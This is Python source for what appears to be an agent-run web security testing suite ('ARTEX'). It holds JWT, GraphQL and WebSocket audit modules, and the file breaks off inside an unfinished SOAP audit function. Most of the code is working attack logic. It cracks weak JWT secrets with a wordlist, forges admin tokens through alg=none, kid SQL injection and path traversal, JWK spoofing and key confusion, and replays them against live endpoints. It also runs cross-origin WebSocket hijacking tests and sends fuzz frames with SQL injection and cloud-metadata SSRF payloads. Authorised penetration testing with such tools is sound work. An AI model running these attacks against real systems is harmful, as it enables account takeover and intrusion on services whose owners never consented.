#!/usr/bin/env python3
# skills/web-hunter/scripts/api_protocol_suite.py
# Advanced Protocol Security Modules for ARTEX + Burp Suite Pro:
#   1. JWT / JOSE Analyzer, Weak-Secret Cracker & Live Replay Verifier
#   2. GraphQL Introspection, Field-Suggestion & Alias-Batching Auditor
#   3. RFC 6455 WebSocket & Cross-Site WebSocket Hijacking (CSWSH) Auditor

import argparse
import base64
import difflib
import hashlib
import hmac
import ipaddress
import json
import os
import re
import socket
import ssl
import struct
import time
import urllib.error
import urllib.parse
import urllib.request

COMMON_WEAK_JWT_SECRETS = [
    "secret", "password", "123456", "12345678", "1234567890", "qwerty", "admin", "changeme",
    "supersecret", "jwtsecret", "mysecret", "key", "private", "test", "dev", "secret123",
    "development", "staging", "production", "default", "token", "artex", "laravel",
    "your-256-bit-secret", "your-secret-key", "shhhhh", "secretkey", "jwt_secret", "topsecret",
    "jwt-secret", "my-secret-key", "super-secret", "springboot", "spring-boot", "application",
    "django-insecure", "flask-secret", "express-secret", "node-secret", "session-secret",
    "auth-secret", "bearer-secret", "0123456789abcdef", "abcdef0123456789", "qwertyuiop",
    "p@ssw0rd", "letmein", "welcome", "passw0rd", "root", "toor", "demo", "sandbox",
    "local", "internal", "master", "oauth_secret", "client_secret", "app_secret",
    "SigningKey", "SecretKey", "JWT_SECRET", "MySecretKeyForJWT", "my_super_secret_key",
    "thisisasecret", "s3cr3t", "keyboardcat", "hunter2", "trustno1", "iloveyou",
]

SENSITIVE_CLAIM_KEYS = {"password", "passwd", "secret", "api_key", "apikey", "private_key", "ssn", "token"}


def _b64url_decode(seg: str) -> bytes:
    s = seg.strip()
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode("ascii"))


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode("ascii").rstrip("=")


def _probe_tcp(host: str, port: int, timeout: float = 0.25) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except Exception:
        return False


def _default_proxy_url(explicit: str | None = None) -> str:
    if explicit is not None:
        return explicit.strip()
    env_p = os.environ.get("BURP_PROXY_URL", "").strip()
    if env_p:
        return env_p
    host = os.environ.get("BURP_HOST", "").strip()
    if host:
        return f"http://{host}:8080"
    return ""


import os, sys as _sys

_COMMON_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "_common"))
if _COMMON_DIR not in _sys.path:
    _sys.path.insert(0, _COMMON_DIR)
from artex_guard import (
    allow_internal_targets as _guard_allow_internal,
    check_ssrf_url as _shared_check_ssrf_url,
    enforce_program_profile as _enforce_program_profile,
    guarded_urlopen as _guarded_urlopen,
    insecure_tls_enabled as _insecure_tls_enabled,
    scale_timeout as _scale_timeout,
)


def _check_ssrf_url(url: str, allow_private_lab: bool = False, strict_dns: bool = False, skip_dns: bool = False):
    if strict_dns:
        os.environ["ARTEX_STRICT_DNS"] = "1"
    eff_internal = bool(allow_private_lab or _guard_allow_internal())
    _enforce_program_profile(url, method="GET", allowed_schemes={"http", "https", "ws", "wss"}, allow_internal=eff_internal, skip_dns=skip_dns)
    _shared_check_ssrf_url(url, allowed_schemes={"http", "https", "ws", "wss"}, allow_internal=eff_internal, skip_dns=skip_dns)


class _ScopedRedirectHandler(urllib.request.HTTPRedirectHandler):
    def __init__(self, allow_private_lab: bool = False, strict_dns: bool = False, skip_dns: bool = False):
        self.allow_private_lab = allow_private_lab
        self.strict_dns = strict_dns
        self.skip_dns = skip_dns

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        _check_ssrf_url(newurl, allow_private_lab=self.allow_private_lab, strict_dns=self.strict_dns, skip_dns=self.skip_dns)
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def _http_exchange(url: str, method: str = "GET", headers: dict | None = None, body: str | None = None,
                   proxy_url: str = "", timeout: float = 10.0,
                   allow_private_lab: bool = False, strict_dns: bool = False) -> dict:
    req_headers = dict(headers or {})
    data_bytes = body.encode("utf-8") if body else None
    used_proxy = False
    proxy_handlers = []
    if proxy_url:
        parsed_proxy = urllib.parse.urlparse(proxy_url)
        phost = parsed_proxy.hostname or "127.0.0.1"
        pport = parsed_proxy.port or 8080
        if _probe_tcp(phost, pport, timeout=0.25):
            proxy_handlers.append(urllib.request.ProxyHandler({
                "http": f"http://{phost}:{pport}",
                "https": f"http://{phost}:{pport}",
            }))
            used_proxy = True
    _check_ssrf_url(url, allow_private_lab=allow_private_lab, strict_dns=strict_dns, skip_dns=used_proxy)
    handlers = [_ScopedRedirectHandler(allow_private_lab=allow_private_lab, strict_dns=strict_dns, skip_dns=used_proxy)] + proxy_handlers
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, data=data_bytes, headers=req_headers, method=method.upper())
    t0 = time.monotonic()
    try:
        with opener.open(req, timeout=timeout) as resp:
            raw = resp.read(65536).decode("utf-8", errors="replace")
            return {
                "status_code": resp.status,
                "headers": dict(resp.headers),
                "body": raw,
                "elapsed_ms": round((time.monotonic() - t0) * 1000, 2),
                "proxied": used_proxy,
            }
    except urllib.error.HTTPError as e:
        raw = e.read(65536).decode("utf-8", errors="replace")
        return {
            "status_code": e.code,
            "headers": dict(e.headers),
            "body": raw,
            "elapsed_ms": round((time.monotonic() - t0) * 1000, 2),
            "proxied": used_proxy,
        }
    except Exception as e:
        return {
            "status_code": 0,
            "headers": {},
            "body": "",
            "elapsed_ms": round((time.monotonic() - t0) * 1000, 2),
            "proxied": used_proxy,
            "error": str(e),
        }


def decode_jwt(token: str) -> dict:
    tok = token.strip()
    if tok.lower().startswith("bearer "):
        tok = tok[7:].strip()
    parts = tok.split(".")
    if len(parts) != 3:
        raise ValueError("Token must have 3 dot-separated JWS segments")
    header = json.loads(_b64url_decode(parts[0]).decode("utf-8"))
    payload = json.loads(_b64url_decode(parts[1]).decode("utf-8"))
    return {
        "raw": tok,
        "header": header,
        "payload": payload,
        "signing_input": f"{parts[0]}.{parts[1]}".encode("ascii"),
        "signature_b64": parts[2],
        "signature_bytes": _b64url_decode(parts[2]) if parts[2] else b"",
    }


def sign_hs_jwt(header: dict, payload: dict, secret: str) -> str:
    alg = str(header.get("alg", "HS256")).upper()
    digest_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
    hfn = digest_map.get(alg)
    if hfn is None:
        raise ValueError(f"Unsupported HMAC alg '{alg}'")
    h_seg = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p_seg = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{h_seg}.{p_seg}".encode("ascii")
    sig = _b64url_encode(hmac.new(secret.encode("utf-8"), signing_input, hfn).digest())
    return f"{h_seg}.{p_seg}.{sig}"


_JWT_SOFT_REJECT_RE = re.compile(
    r'(?i)(?:\"(?:ok|success|authenticated|authorized)\"\s*:\s*false|\b(?:unauthorized|access\s+denied|forbidden|authentication\s+required|invalid\s+token|token\s+expired)\b)'
)


def _is_soft_auth_reject(body: str) -> bool:
    txt = (body or "").strip()
    if not txt:
        return False
    if _JWT_SOFT_REJECT_RE.search(txt):
        return True
    try:
        j = json.loads(txt)
        if isinstance(j, dict) and j.get("error") and len(j) <= 3:
            return True
    except Exception:
        pass
    return False


def audit_jwt(config: dict) -> dict:
    token = str(config.get("token", "") or "").strip()
    if not token:
        return {"error": "token is required"}
    try:
        parsed = decode_jwt(token)
    except Exception as e:
        return {"error": f"Invalid JWT: {e}"}

    header = parsed["header"]
    payload = parsed["payload"]
    alg = str(header.get("alg", "") or "")
    hygiene_findings = []

    if alg.lower() == "none" or not parsed["signature_bytes"]:
        hygiene_findings.append({"severity": "HIGH", "type": "unsigned_or_alg_none", "detail": f"JWT uses alg={alg!r} with empty signature"})
    if "exp" not in payload:
        hygiene_findings.append({"severity": "LOW", "type": "missing_exp", "detail": "JWT payload omits expiration ('exp') claim"})
    elif isinstance(payload.get("exp"), (int, float)) and payload["exp"] < time.time():
        hygiene_findings.append({"severity": "INFO", "type": "expired_token", "detail": "Supplied JWT 'exp' claim is in the past"})

    leaked_keys = [k for k in payload.keys() if str(k).lower() in SENSITIVE_CLAIM_KEYS]
    if leaked_keys:
        hygiene_findings.append({"severity": "MEDIUM", "type": "sensitive_claims_in_jwt", "detail": f"Sensitive claim keys found in unencrypted JWT payload: {leaked_keys}"})

    # Offline weak HMAC secret audit
    cracked_secret = None
    if alg.upper() in ("HS256", "HS384", "HS512") and parsed["signature_bytes"]:
        digest_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
        hfn = digest_map[alg.upper()]
        candidates = list(COMMON_WEAK_JWT_SECRETS)
        for s in (config.get("extra_secrets") or []):
            if str(s) not in candidates:
                candidates.append(str(s))
        replay_url = str(config.get("replay_url", "") or "")
        if replay_url:
            rhost = (urllib.parse.urlparse(replay_url).hostname or "").split(":")[0]
            if rhost:
                candidates.extend([rhost, rhost.split(".")[0], f"{rhost}-secret"])
        for cand in candidates:
            mac = hmac.new(cand.encode("utf-8"), parsed["signing_input"], hfn).digest()
            if hmac.compare_digest(mac, parsed["signature_bytes"]):
                cracked_secret = cand
                hygiene_findings.append({"severity": "CRITICAL", "type": "weak_hmac_secret", "detail": f"JWT {alg} secret cracked offline via dictionary match"})
                break

    overrides = config.get("claim_overrides")
    if not isinstance(overrides, dict) or not overrides:
        overrides = {}
        for key in ("role", "roles", "isAdmin", "is_admin", "admin", "scope"):
            if key in payload:
                if key == "role":
                    overrides[key] = "admin"
                elif key in ("isAdmin", "is_admin", "admin"):
                    overrides[key] = True
                elif key == "roles":
                    overrides[key] = ["admin"]
                elif key == "scope":
                    overrides[key] = f"{payload[key]} admin".strip()
        if not overrides:
            overrides = {"role": "admin"}

    escalated_payload = dict(payload)
    escalated_payload.update(overrides)
    enc_pay = _b64url_encode(json.dumps(escalated_payload, separators=(",", ":")).encode("utf-8"))

    attack_candidates = []
    # 1. alg=none bypasses
    for none_alg in ("none", "None"):
        none_hdr = dict(header)
        none_hdr["alg"] = none_alg
        enc_hdr = _b64url_encode(json.dumps(none_hdr, separators=(",", ":")).encode("utf-8"))
        attack_candidates.append({
            "name": f"alg_{none_alg}_bypass",
            "token": f"{enc_hdr}.{enc_pay}.",
        })
    # 2. Cracked HMAC full forged token
    if cracked_secret is not None:
        attack_candidates.append({
            "name": "forged_weak_hmac_admin",
            "token": sign_hs_jwt(header, escalated_payload, cracked_secret),
        })
    # 3. Unverified signature tampering (server fails to verify sig)
    orig_hdr_seg = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    attack_candidates.append({
        "name": "tampered_payload_original_sig",
        "token": f"{orig_hdr_seg}.{enc_pay}.{parsed['signature_b64']}",
    })
    # 4. kid path traversal, SQLi/cmd probes, jwk spoofing, RS->HS key confusion, & OOB jku
    kid_hdr = dict(header)
    kid_hdr["kid"] = "../../../../dev/null"
    attack_candidates.append({
        "name": "kid_path_traversal",
        "token": f"{_b64url_encode(json.dumps(kid_hdr, separators=(',', ':')).encode('utf-8'))}.{enc_pay}.",
    })
    kid_sqli_hdr = dict(header)
    kid_sqli_hdr["kid"] = "' UNION SELECT 'artex'-- "
    attack_candidates.append({
        "name": "kid_sqli_union_secret",
        "token": sign_hs_jwt({"alg": "HS256", "typ": "JWT", "kid": kid_sqli_hdr["kid"]}, escalated_payload, "artex"),
    })
    # Embedded JWK header confusion attempt
    jwk_hdr = dict(header)
    jwk_hdr["jwk"] = {"kty": "oct", "k": _b64url_encode(b"artex-jwk-secret")}
    attack_candidates.append({
        "name": "embedded_jwk_spoof",
        "token": sign_hs_jwt({"alg": "HS256", "typ": "JWT", "jwk": jwk_hdr["jwk"]}, escalated_payload, "artex-jwk-secret"),
    })
    # RS/ES -> HS256 public-key confusion when caller provides public_key_pem
    pub_pem = str(config.get("public_key_pem", "") or "")
    if pub_pem and alg.upper().startswith(("RS", "ES", "PS")):
        hs_hdr = dict(header)
        hs_hdr["alg"] = "HS256"
        attack_candidates.append({
            "name": "rs_to_hs256_key_confusion",
            "token": sign_hs_jwt(hs_hdr, escalated_payload, pub_pem),
        })
    oob_domain = str(config.get("oob_domain", "") or "").strip()
    if oob_domain:
        jku_hdr = dict(header)
        jku_hdr["jku"] = f"https://{oob_domain}/artex-jwks.json"
        attack_candidates.append({
            "name": "jku_ssrf_probe",
            "token": f"{_b64url_encode(json.dumps(jku_hdr, separators=(',', ':')).encode('utf-8'))}.{enc_pay}.{parsed['signature_b64']}",
        })

    allow_lab = bool(config.get("allow_private_lab", False))
    strict_dns = bool(config.get("strict_dns", False))
    replay_results = []
    confirmed_vulns = []
    replay_url = str(config.get("replay_url", "") or "").strip()
    if replay_url:
        _check_ssrf_url(replay_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
        method = str(config.get("method", "GET") or "GET").upper()
        base_hdrs = dict(config.get("headers") or {})
        body = config.get("body")
        proxy_url = _default_proxy_url(config.get("proxy_url"))
        auth_header = str(config.get("auth_header", "Authorization") or "Authorization")
        auth_prefix = str(config.get("auth_prefix", "Bearer ") if config.get("auth_prefix") is not None else "Bearer ")
        cookie_name = str(config.get("cookie_name", "") or "").strip()

        def _with_token(tok: str) -> dict:
            h = dict(base_hdrs)
            if cookie_name:
                existing = h.get("Cookie", "")
                h["Cookie"] = f"{existing}; {cookie_name}={tok}".strip("; ")
            else:
                h[auth_header] = f"{auth_prefix}{tok}"
            return h

        baseline = _http_exchange(replay_url, method=method, headers=_with_token(parsed["raw"]), body=body, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
        noauth = _http_exchange(replay_url, method=method, headers=base_hdrs, body=body, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
        sim_base_noauth = round(difflib.SequenceMatcher(None, baseline["body"][:2000], noauth["body"][:2000]).quick_ratio(), 3)
        baseline_ok = 200 <= baseline["status_code"] < 300 and not _is_soft_auth_reject(baseline["body"])
        noauth_rejected = (
            baseline["status_code"] != noauth["status_code"]
            or _is_soft_auth_reject(noauth["body"])
            or sim_base_noauth < 0.80
        )

        for cand in attack_candidates:
            r = _http_exchange(replay_url, method=method, headers=_with_token(cand["token"]), body=body, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
            sim_base = round(difflib.SequenceMatcher(None, baseline["body"][:2000], r["body"][:2000]).quick_ratio(), 3)
            sim_noauth = round(difflib.SequenceMatcher(None, noauth["body"][:2000], r["body"][:2000]).quick_ratio(), 3)
            accepted = (
                200 <= r["status_code"] < 300
                and baseline_ok
                and noauth_rejected
                and not _is_soft_auth_reject(r["body"])
                and r["status_code"] == baseline["status_code"]
                and (sim_noauth < 0.85 or sim_base >= 0.85)
            )
            entry = {
                "attack": cand["name"],
                "status_code": r["status_code"],
                "length": len(r["body"]),
                "similarity_to_baseline": sim_base,
                "accepted_as_authenticated": accepted,
                "body_snippet": r["body"][:300],
            }
            replay_results.append(entry)
            if accepted:
                confirmed_vulns.append({"attack": cand["name"], "status_code": r["status_code"], "severity": "CRITICAL"})

    return {
        "status": "audited",
        "header": header,
        "payload": payload,
        "alg": alg,
        "cracked_hmac_secret": cracked_secret,
        "hygiene_findings": hygiene_findings,
        "attack_candidates_generated": len(attack_candidates),
        "replay_results": replay_results,
        "confirmed_vulnerabilities": confirmed_vulns,
    }


def audit_graphql(config: dict) -> dict:
    url = str(config.get("url", "") or "").strip()
    if not url:
        return {"error": "url is required"}
    allow_lab = bool(config.get("allow_private_lab", False))
    strict_dns = bool(config.get("strict_dns", False))
    _check_ssrf_url(url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    proxy_url = _default_proxy_url(config.get("proxy_url"))
    headers = dict(config.get("headers") or {})
    headers.setdefault("Content-Type", "application/json")

    base_resp = _http_exchange(url, method="POST", headers=headers, body='{"query":"{__typename}"}', proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    intro_body = json.dumps({"query": "query ArtexIntrospect{__schema{queryType{name}mutationType{name}types{name kind}}}"})
    intro_resp = _http_exchange(url, method="POST", headers=headers, body=intro_body, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)

    introspection_enabled = False
    schema_types_count = 0
    mutation_type = None
    query_type = None
    try:
        j = json.loads(intro_resp["body"])
        sch = (j.get("data") or {}).get("__schema")
        if isinstance(sch, dict) and sch.get("types"):
            introspection_enabled = True
            schema_types_count = len(sch["types"])
            mutation_type = (sch.get("mutationType") or {}).get("name")
            query_type = (sch.get("queryType") or {}).get("name")
    except Exception:
        pass

    # Field suggestion disclosure check
    typo_resp = _http_exchange(url, method="POST", headers=headers, body='{"query":"{artexMissingField9912}"}', proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    field_suggestions_exposed = "did you mean" in typo_resp["body"].lower() or "suggestions" in typo_resp["body"].lower()

    # Alias batching check (non-destructive 10x __typename alias batch)
    aliases = " ".join(f"a{i}:__typename" for i in range(10))
    alias_resp = _http_exchange(url, method="POST", headers=headers, body=json.dumps({"query": f"query{{{aliases}}}"}), proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    alias_batching_allowed = False
    try:
        aj = json.loads(alias_resp["body"])
        if isinstance(aj.get("data"), dict) and len(aj["data"]) >= 10:
            alias_batching_allowed = True
    except Exception:
        pass

    # HTTP Array Batching DoS / Rate-limit check
    batch_payload = json.dumps([{"query": "{__typename}"}, {"query": "{__typename}"}, {"query": "{__typename}"}])
    batch_resp = _http_exchange(url, method="POST", headers=headers, body=batch_payload, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    array_batching_allowed = False
    try:
        bj = json.loads(batch_resp["body"])
        if isinstance(bj, list) and len(bj) >= 3:
            array_batching_allowed = True
    except Exception:
        pass

    # Nested / circular query depth check (12 levels of __typename)
    nested_q = "{ " + " ".join("__typename" for _ in range(12)) + " }"
    if config.get("nested_field"):
        nf = str(config["nested_field"])
        nested_q = "{ " + (f"{nf} {{ " * 10) + "__typename" + (" }" * 10) + " }"
    depth_resp = _http_exchange(url, method="POST", headers=headers, body=json.dumps({"query": nested_q}), proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    deep_nesting_allowed = depth_resp["status_code"] == 200 and "depth" not in depth_resp["body"].lower() and "data" in depth_resp["body"]

    # WebSocket graphql-ws subscription probe
    ws_url = url.replace("https://", "wss://", 1).replace("http://", "ws://", 1)
    ws_sub_resp = _open_ws_and_probe(ws_url, None, headers, probe_msg='{"type":"connection_init","payload":{}}', proxy_url=proxy_url, timeout=2.0, allow_private_lab=allow_lab, strict_dns=strict_dns)

    # Per-field BOLA / Unauth vs Auth differential check
    bola_field_exposed = False
    if config.get("headers_b") or any(k.lower() in ("authorization", "cookie") for k in headers):
        diff_hdrs = dict(config.get("headers_b") or {"Content-Type": "application/json"})
        diff_q = str(config.get("bola_query") or '{"query":"{__schema{types{name}}}"}')
        auth_diff = _http_exchange(url, method="POST", headers=headers, body=diff_q, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
        alt_diff = _http_exchange(url, method="POST", headers=diff_hdrs, body=diff_q, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
        if auth_diff["status_code"] == 200 and alt_diff["status_code"] == 200 and '"data"' in alt_diff["body"] and '"errors"' not in alt_diff["body"]:
            bola_field_exposed = True

    findings = []
    if introspection_enabled:
        findings.append({"severity": "LOW", "type": "graphql_introspection_enabled", "types_count": schema_types_count, "query_type": query_type, "mutation_type": mutation_type})
    if field_suggestions_exposed:
        findings.append({"severity": "LOW", "type": "graphql_field_suggestions_enabled"})
    if alias_batching_allowed:
        findings.append({"severity": "MEDIUM", "type": "graphql_alias_batching_unthrottled", "aliases_resolved": 10})
    if array_batching_allowed:
        findings.append({"severity": "MEDIUM", "type": "graphql_array_batching_enabled", "batch_size": 3})
    if deep_nesting_allowed and config.get("nested_field"):
        findings.append({"severity": "MEDIUM", "type": "graphql_unbounded_depth_recursion"})
    if ws_sub_resp.get("upgraded"):
        findings.append({"severity": "LOW", "type": "graphql_ws_subscriptions_reachable", "echo_reply": ws_sub_resp.get("echo_reply", "")})
    if bola_field_exposed:
        findings.append({"severity": "HIGH", "type": "graphql_field_bola_auth_bypass"})

    return {
        "status": "audited",
        "mode": "graphql",
        "url": url,
        "baseline_status": base_resp["status_code"],
        "introspection_enabled": introspection_enabled,
        "schema_types_count": schema_types_count,
        "query_type": query_type,
        "mutation_type": mutation_type,
        "field_suggestions_exposed": field_suggestions_exposed,
        "alias_batching_allowed": alias_batching_allowed,
        "array_batching_allowed": array_batching_allowed,
        "ws_subscription_upgraded": ws_sub_resp.get("upgraded", False),
        "bola_field_exposed": bola_field_exposed,
        "findings": findings,
    }


def _open_ws_and_probe(url: str, origin: str | None, headers: dict, probe_msg: str = "", proxy_url: str = "", timeout: float = 5.0,
                       allow_private_lab: bool = False, strict_dns: bool = False, insecure: bool = False) -> dict:
    _check_ssrf_url(url, allow_private_lab=allow_private_lab, strict_dns=strict_dns)
    parsed = urllib.parse.urlparse(url)
    scheme = parsed.scheme.lower()
    use_tls = scheme in ("wss", "https")
    eff_timeout = _scale_timeout(timeout)
    host = parsed.hostname or ""
    port = parsed.port or (443 if use_tls else 80)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query

    ws_key = base64.b64encode(os.urandom(16)).decode("ascii")
    req_lines = [
        f"GET {path} HTTP/1.1",
        f"Host: {parsed.netloc or host}",
        "Upgrade: websocket",
        "Connection: Upgrade",
        f"Sec-WebSocket-Key: {ws_key}",
        "Sec-WebSocket-Version: 13",
    ]
    if origin is not None:
        req_lines.append(f"Origin: {origin}")
    for k, v in (headers or {}).items():
        if k.lower() in ("host", "upgrade", "connection", "sec-websocket-key", "sec-websocket-version", "origin"):
            continue
        req_lines.append(f"{k}: {v}")
    raw_upgrade = ("\r\n".join(req_lines) + "\r\n\r\n").encode("utf-8")

    sock = None
    used_proxy = False
    try:
        if proxy_url:
            pp = urllib.parse.urlparse(proxy_url)
            ph, pport = pp.hostname or "127.0.0.1", pp.port or 8080
            if _probe_tcp(ph, pport, timeout=0.25):
                sock = socket.create_connection((ph, pport), timeout=eff_timeout)
                connect_req = f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode("ascii")
                sock.sendall(connect_req)
                t_resp = sock.recv(4096)
                if b" 200 " not in t_resp.split(b"\r\n", 1)[0]:
                    sock.close()
                    sock = None
                else:
                    used_proxy = True
        if sock is None:
            sock = socket.create_connection((host, port), timeout=eff_timeout)
        if use_tls:
            ctx = ssl.create_default_context()
            if insecure or _insecure_tls_enabled():
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)

        sock.settimeout(eff_timeout)
        sock.sendall(raw_upgrade)
        resp_buf = bytearray()
        while b"\r\n\r\n" not in resp_buf and len(resp_buf) < 16384:
            chunk = sock.recv(2048)
            if not chunk:
                break
            resp_buf.extend(chunk)
        head_text = bytes(resp_buf.split(b"\r\n\r\n", 1)[0]).decode("iso-8859-1", errors="replace")
        status_line = head_text.splitlines()[0] if head_text.splitlines() else ""
        parts = status_line.split(" ", 2)
        status_code = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else 0
        echo_reply = ""

        if status_code == 101 and probe_msg:
            payload_b = probe_msg.encode("utf-8")
            mask = os.urandom(4)
            header_b = bytearray([0x81])
            plen = len(payload_b)
            if plen < 126:
                header_b.append(0x80 | plen)
            elif plen < 65536:
                header_b.append(0x80 | 126)
                header_b.extend(struct.pack("!H", plen))
            else:
                header_b.append(0x80 | 127)
                header_b.extend(struct.pack("!Q", plen))
            header_b.extend(mask)
            masked = bytes(payload_b[i] ^ mask[i % 4] for i in range(plen))
            sock.sendall(bytes(header_b) + masked)
            sock.settimeout(1.2)
            try:
                frame = bytearray(resp_buf.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in resp_buf else b"")
                while len(frame) < 262144:
                    if len(frame) >= 2:
                        rlen_p = frame[1] & 0x7F
                        hdr_sz = 2 + (2 if rlen_p == 126 else (8 if rlen_p == 127 else 0)) + (4 if (frame[1] & 0x80) else 0)
                        if len(frame) >= hdr_sz:
                            if rlen_p == 126:
                                rlen_p = struct.unpack("!H", frame[2:4])[0]
                            elif rlen_p == 127:
                                rlen_p = struct.unpack("!Q", frame[2:10])[0]
                            if len(frame) >= hdr_sz + rlen_p:
                                break
                    chunk = sock.recv(16384)
                    if not chunk:
                        break
                    frame.extend(chunk)
                if len(frame) >= 2:
                    rlen = frame[1] & 0x7F
                    offset = 2
                    if rlen == 126 and len(frame) >= 4:
                        rlen = struct.unpack("!H", frame[2:4])[0]
                        offset = 4
                    elif rlen == 127 and len(frame) >= 10:
                        rlen = struct.unpack("!Q", frame[2:10])[0]
                        offset = 10
                    if frame[1] & 0x80 and len(frame) >= offset + 4:
                        mkey = bytes(frame[offset:offset + 4])
                        offset += 4
                        fdata = bytes(frame[offset + i] ^ mkey[i % 4] for i in range(min(rlen, len(frame) - offset)))
                    else:
                        fdata = bytes(frame[offset:offset + rlen])
                    echo_reply = fdata.decode("utf-8", errors="replace")[:500]
            except Exception:
                pass
        if status_code == 101:
            # Clean masked Close frame
            mask = os.urandom(4)
            try:
                sock.sendall(bytes([0x88, 0x80]) + mask)
            except Exception:
                pass

        return {
            "origin_sent": origin,
            "status_code": status_code,
            "upgraded": status_code == 101,
            "proxied": used_proxy,
            "echo_reply": echo_reply,
            "status_line": status_line,
        }
    except Exception as e:
        return {"origin_sent": origin, "status_code": 0, "upgraded": False, "error": str(e)}
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass


def audit_websocket_cswsh(config: dict) -> dict:
    url = str(config.get("url", "") or "").strip()
    if not url:
        return {"error": "url is required"}
    allow_lab = bool(config.get("allow_private_lab", False))
    strict_dns = bool(config.get("strict_dns", False))
    _check_ssrf_url(url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    parsed = urllib.parse.urlparse(url)
    trusted_origin = f"{'https' if parsed.scheme in ('wss', 'https') else 'http'}://{parsed.netloc}"
    headers = dict(config.get("headers") or {})
    evil_origin = str(config.get("evil_origin", "https://evil-artex.example") or "https://evil-artex.example")
    probe_msg = str(config.get("probe_message", "") or "")
    proxy_url = _default_proxy_url(config.get("proxy_url"))

    baseline = _open_ws_and_probe(url, trusted_origin, headers, probe_msg=probe_msg, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    evil_test = _open_ws_and_probe(url, evil_origin, headers, probe_msg=probe_msg, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)
    null_test = _open_ws_and_probe(url, "null", headers, probe_msg=probe_msg, proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns)

    has_auth = any(k.lower() in ("cookie", "authorization", "x-auth-token", "x-api-key") for k in headers)
    noauth_headers = {k: v for k, v in headers.items() if k.lower() not in ("cookie", "authorization", "x-auth-token", "x-api-key")}
    noauth_test = _open_ws_and_probe(url, trusted_origin, noauth_headers, probe_msg="", proxy_url=proxy_url, allow_private_lab=allow_lab, strict_dns=strict_dns) if has_auth else None

    findings = []
    if evil_test["upgraded"] or null_test["upgraded"]:
        sev = "HIGH" if (has_auth and (noauth_test is None or not noauth_test["upgraded"])) else "MEDIUM"
        findings.append({
            "severity": sev,
            "type": "cross_site_websocket_hijacking_cswsh",
            "detail": (
                f"WebSocket handshake accepted cross-origin upgrade "
                f"(arbitrary_origin={evil_test['upgraded']}, null_origin={null_test['upgraded']}, has_auth_headers={has_auth})"
            ),
        })

    # Active stateful WebSocket frame fuzzer (text JSON, continuation fragments, binary opcode, ping)
    fuzz_frames = [
        ("text_json_canary", '{"action":"__proto__","id":"\' OR 1=1--","probe":"<artex_ws>"}'),
        ("text_cmd_canary", '{"cmd":"id","url":"http://169.254.169.254/latest/meta-data/"}'),
        ("fragment_continuation", probe_msg or '{"ping":"artex_frag"}'),
        ("ping_opcode", "PING"),
    ]
    fuzz_results = []
    if baseline.get("upgraded"):
        for ftag, fbody in fuzz_frames:
            fr = _open_ws_and_probe(url, trusted_origin, headers, probe_msg=fbody, proxy_url=proxy_url, timeout=2.0, allow_private_lab=allow_lab, strict_dns=strict_dns)
            fuzz_results.append({"probe": ftag, "upgraded": fr.get("upgraded"), "echo_reply": fr.get("echo_reply", "")})

    return {
        "status": "audited",
        "mode": "websocket",
        "url": url,
        "has_auth_headers": has_auth,
        "tests": {
            "trusted_origin": baseline,
            "arbitrary_origin": evil_test,
            "null_origin": null_test,
            "unauthenticated": noauth_test,
        },
        "fuzz_frame_results": fuzz_results,
        "findings": findings,
    }


def audit_soap(cfg: dict) -> dict:
    """Audit SOAP endpoints for action spoofing, fault/stack leak, and XML XXE/entity reflection."""
    url = str(cfg.get("url") or cfg.get("replay_url") or "").strip()
    if not url:
        return {"error": "url is required for soap audit"}
    proxy_url = _default_proxy_url(cfg.get("proxy_url"))
    allow_lab = bool(cfg.get("allow_private_lab", False)) or _guard_allow_internal()
    strict_dns = bool(cfg.get("strict_dns", False))
    _check_ssrf_url(url, allow_private_lab=allow_lab, strict_dns=strict_dns, skip_dns=bool(proxy_url))
    action = str(cfg.get("soap_action") or "GetInfo")
    operation = str(cfg.get("operation") or action.rsplit("/", 1)[-1] or "GetInfo")
    oob_url = str(cfg.get("oob_url") or "")
